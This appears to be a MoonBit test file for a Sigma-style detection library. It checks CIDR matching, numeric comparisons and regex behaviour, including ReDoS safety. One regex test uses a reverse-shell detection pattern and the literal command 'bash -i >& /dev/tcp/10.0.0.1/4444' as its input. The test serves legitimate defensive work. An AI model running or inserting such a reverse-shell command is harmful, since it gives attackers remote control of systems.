///|
test "IPv4 CIDR matching edge cases" {
  assert_true(@moonsigma.cidr_match("10.0.0.0/8", "10.255.0.1"))
  assert_false(@moonsigma.cidr_match("10.0.0.0/8", "11.0.0.1"))
  assert_true(@moonsigma.cidr_match("192.168.1.42/32", "192.168.1.42"))
  assert_false(@moonsigma.cidr_match("192.168.1.42/32", "192.168.1.43"))
  assert_true(@moonsigma.cidr_match("0.0.0.0/0", "203.0.113.9"))
  assert_false(@moonsigma.cidr_match("192.168.0.0/16", "not-an-ip"))
  let mut caught = false
  try {
    let _ = @moonsigma.cidr_match("10.0.0.0/33", "10.0.0.1")
  } catch {
    @moonsigma.SigmaError::ModifierError(_) => caught = true
    _ => ()
  }
  assert_true(caught)
}

///|
test "IPv6 CIDR matching including compression and embedded IPv4" {
  assert_true(@moonsigma.cidr_match("fe80::/10", "fe80::1ff:fe23:4567:890a"))
  assert_false(@moonsigma.cidr_match("fe80::/10", "fe00::1"))
  assert_true(@moonsigma.cidr_match("::1/128", "0:0:0:0:0:0:0:1"))
  assert_true(
    @moonsigma.cidr_match("::ffff:192.0.2.0/120", "::ffff:192.0.2.55"),
  )
  assert_false(
    @moonsigma.cidr_match("::ffff:192.0.2.0/120", "::ffff:192.0.3.1"),
  )
  assert_true(@moonsigma.cidr_match("2001:db8::/32", "2001:db8:abcd::1"))
}

///|
test "numeric comparison helper" {
  assert_true(@moonsigma.compare_numeric(Lt, 3.0, 5.0))
  assert_false(@moonsigma.compare_numeric(Lt, 5.0, 5.0))
  assert_true(@moonsigma.compare_numeric(Lte, 5.0, 5.0))
  assert_true(@moonsigma.compare_numeric(Gt, 10.5, 10.0))
  assert_true(@moonsigma.compare_numeric(Gte, 10.0, 10.0))
}

///|
test "regex engine features and ReDoS safety" {
  assert_true(
    @moonsigma.regex_match(
      "^bash\\s+-i\\s+>&\\s*/dev/tcp/\\d+\\.\\d+", "bash -i >& /dev/tcp/10.0.0.1/4444",
    ),
  )
  assert_false(@moonsigma.regex_match("^exact$", "not exact"))
  assert_true(
    @moonsigma.regex_match("(?i)powershell", "C:\\Windows\\PowerShell.exe"),
  )
  assert_true(@moonsigma.regex_match("\\bcmd\\.exe\\b", "run cmd.exe now"))
  assert_false(@moonsigma.regex_match("\\bcmd\\.exe\\b", "mycmd.exe"))
  assert_true(@moonsigma.regex_match("a{2,4}b", "aaab"))
  assert_false(@moonsigma.regex_match("^a{2,4}b$", "aaaaab"))
  assert_true(@moonsigma.regex_match("(cat|dog)s?", "two dogs"))
  assert_true(@moonsigma.regex_match("[^0-9]+", "abc"))
  assert_false(@moonsigma.regex_match("^[^0-9]+$", "123"))
  // ReDoS stress test: must terminate instantaneously in Thompson NFA
  let many_a = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
  assert_false(@moonsigma.regex_match("(a+)+b", many_a))
}
